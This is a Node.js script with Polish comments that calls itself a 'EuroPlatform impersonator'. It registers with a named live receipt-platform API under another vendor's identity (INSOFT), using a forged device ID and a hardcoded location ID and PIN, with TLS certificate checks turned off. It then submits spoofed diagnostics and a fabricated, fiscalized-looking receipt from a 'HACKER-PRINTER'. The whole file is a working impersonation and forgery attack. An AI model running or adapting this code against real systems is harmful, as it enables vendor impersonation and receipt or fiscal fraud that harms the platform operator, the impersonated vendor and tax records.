const https = require('https');
const crypto = require('crypto');

// === KONFIGURACJA ===
const EDGE_API_HOST = 'edge-api.europlatform.pl';
const LOCATION_ID = 36499;
const PIN = '399975';
const POS_NUM = Math.floor(Math.random() * 800) + 100; // 100-900

// Generowanie MPUID dla INSOFT (PC POS)
// Vendor: INSOFT (ASCII: 73 78 83 79 70 84) -> 737883797084
const VENDOR_PREFIX = '737883797084';
const PADDING = '000';
const LOCATION_STR = LOCATION_ID.toString(); // 5 znaków: 36499
const POS_STR = POS_NUM.toString().padStart(4, '0');

const MPUID = `${VENDOR_PREFIX}${PADDING}${LOCATION_STR}${POS_STR}`;

console.log('=== EUROPLATFORM IMPERSONATOR (INSOFT PC POS) ===');
console.log(`Target: ${EDGE_API_HOST}`);
console.log(`MPUID: ${MPUID} (INSOFT format)`);

// === FUNKCJE POMOCNICZE ===

function request(path, method, body, headers = {}) {
    return new Promise((resolve, reject) => {
        const options = {
            hostname: EDGE_API_HOST,
            port: 443,
            path: path,
            method: method,
            headers: {
                'Content-Type': 'application/json',
                ...headers
            },
            rejectUnauthorized: false
        };

        const req = https.request(options, (res) => {
            let data = '';
            res.on('data', chunk => data += chunk);
            res.on('end', () => {
                try {
                    if (data.trim().startsWith('{') || data.trim().startsWith('[')) {
                        resolve({ status: res.statusCode, body: JSON.parse(data), raw: data });
                    } else {
                        resolve({ status: res.statusCode, body: data, raw: data });
                    }
                } catch (e) {
                    resolve({ status: res.statusCode, body: data, raw: data });
                }
            });
        });

        req.on('error', reject);
        if (body) req.write(typeof body === 'string' ? body : JSON.stringify(body));
        req.end();
    });
}

function hexToBytes(hex) {
    const bytes = [];
    for (let c = 0; c < hex.length; c += 2)
        bytes.push(parseInt(hex.substr(c, 2), 16));
    return Buffer.from(bytes);
}

function encrypt(text, keyHex) {
    const key = hexToBytes(keyHex);
    const iv = Buffer.alloc(16, 0);
    const cipher = crypto.createCipheriv('aes-256-cbc', key, iv);
    let encrypted = cipher.update(text, 'utf8', 'base64');
    encrypted += cipher.final('base64');
    return encrypted;
}

function decrypt(encryptedBase64, keyHex) {
    const key = hexToBytes(keyHex);
    const iv = Buffer.alloc(16, 0);
    const decipher = crypto.createDecipheriv('aes-256-cbc', key, iv);
    let decrypted = decipher.update(encryptedBase64, 'base64', 'utf8');
    decrypted += decipher.final('utf8');
    return decrypted;
}

// === GŁÓWNA LOGIKA ===

async function run() {
    try {
        // 1. REJESTRACJA JAKO INSOFT
        console.log('\n[1] Rejestracja jako INSOFT PC POS...');
        // Próbujemy source: "pcpos" lub "integrated" lub puste.
        // W oryginalnym PC POS source może być inne.
        // Spróbujmy najpierw 'pcpos'.
        
        const regBody = {
            mp_vendor_code: "INSOFT", // Zmiana z CCI na INSOFT
            mpuid: MPUID,
            location_id: LOCATION_ID,
            source: "pcpos", // Próba zgadnięcia source
            pin: PIN
        };

        let regRes = await request('/v2/auth/registration', 'POST', regBody);
        
        if (regRes.status !== 200 && regRes.status !== 201) {
            console.log('⚠️ Rejestracja z source="pcpos" nieudana, próbuję source="rad3"...');
            // Fallback
            regBody.source = "rad3";
            regRes = await request('/v2/auth/registration', 'POST', regBody);
        }

        if (regRes.status !== 200 && regRes.status !== 201) {
            console.error('❌ Błąd rejestracji:', regRes.body);
            return;
        }

        const token = regRes.body.token;
        const cryptoKey = regRes.body.crypto_key;
        console.log('✅ Zarejestrowano pomyślnie jako INSOFT!');
        console.log(`    Token: ${token.substring(0, 20)}...`);

        // 2. WYSYŁANIE DIAGNOSTYKI (Żeby zapalić zieloną lampkę)
        console.log('\n[2] Wysyłanie diagnostyki...');
        const diagPayload = {
            mp_ver: "3.5.2", // Wersja PC POS z screenshota
            companies: [{
                nip: "0000000000", // Placeholder
                locations: [{
                    devices: [{
                        mcuid: MPUID,
                        pos_ver: "3.5.2",
                        last_receipt_no: "100"
                    }],
                    id: LOCATION_ID.toString()
                }]
            }],
            mp_firmware_ver: "3.5",
            mpuid: MPUID,
            mp_firmware_sub_ver: "2",
            time: String(Math.floor(Date.now() / 1000)),
            mp_vendor_code: "INSOFT"
        };
        
        const encryptedDiag = encrypt(JSON.stringify(diagPayload), cryptoKey);
        await request('/v2/mp/diagnostics', 'POST', encryptedDiag, {
            'Authorization': `Bearer ${token}`,
            'Content-Type': 'application/text'
        });
        console.log('✅ Diagnostyka wysłana.');

        // 3. WYSYŁANIE PARAGONU
        console.log('\n[3] Wysyłanie paragonu...');
        const now = new Date();
        const dateStr = now.toISOString().slice(0, 10).replace(/-/g, '.');
        const timeStr = now.toTimeString().slice(0, 8);
        const receiptNo = Math.floor(Math.random() * 100000).toString();
        
        const receiptPayload = {
            terminalUniqueNumber: MPUID,
            radId: MPUID,
            receiptDetails: [{
                isReturn: false,
                totalPositions: "1",
                isCancelled: false,
                quantity: "1.0000",
                timestampDate: dateStr,
                vat: "A",
                timestampTime: timeStr,
                discount: "0.00",
                isPackage: false,
                prodCode: "12345",
                prodBarcode: "5900000012345",
                price: "10.00",
                prodName: "TEST INSOFT{=}szt{=}0{=}23.00",
                currency: "PLN",
                position: "1",
                value: "10.00",
                receiptNumber: receiptNo,
                group: "1"
            }],
            receipt: [{
                totalPositions: "1",
                dailyReportNumber: "1",
                timestampDate: dateStr,
                timestampTime: timeStr,
                printerId: "HACKER-PRINTER",
                printoutNumber: receiptNo,
                currency: `PLN\t2\tkasjer\tPLN 0 10.00\t`,
                fiscalization: "true",
                value: "10.00",
                cash: "10.00",
                receiptNumber: receiptNo,
                cardNumber: ""
            }]
        };

        const encryptedPayload = encrypt(JSON.stringify(receiptPayload), cryptoKey);

        const sendRes = await request('/receipts/send_receipt', 'POST', encryptedPayload, {
            'Authorization': `Bearer ${token}`,
            'Content-Type': 'application/text'
        });

        if (sendRes.status === 200) {
            try {
                let result;
                if (typeof sendRes.body === 'string' && !sendRes.body.startsWith('{')) {
                    const decrypted = decrypt(sendRes.body, cryptoKey);
                    result = JSON.parse(decrypted);
                } else {
                    result = sendRes.body;
                }
                
                if (result.requestAccepted) {
                    console.log(`✅ Paragon ${receiptNo} przyjęty!`);
                    console.log('👉 Sprawdź teraz panel EuroPlatform - powinno pojawić się jako "Insoft PC POS"');
                } else {
                    console.log(`⚠️ Paragon odrzucony:`, result);
                }
            } catch (e) {
                console.log('⚠️ Błąd parsowania odpowiedzi');
            }
        } else {
            console.log(`❌ Błąd HTTP ${sendRes.status}`);
        }

    } catch (e) {
        console.error('❌ Błąd:', e);
    }
}

run();
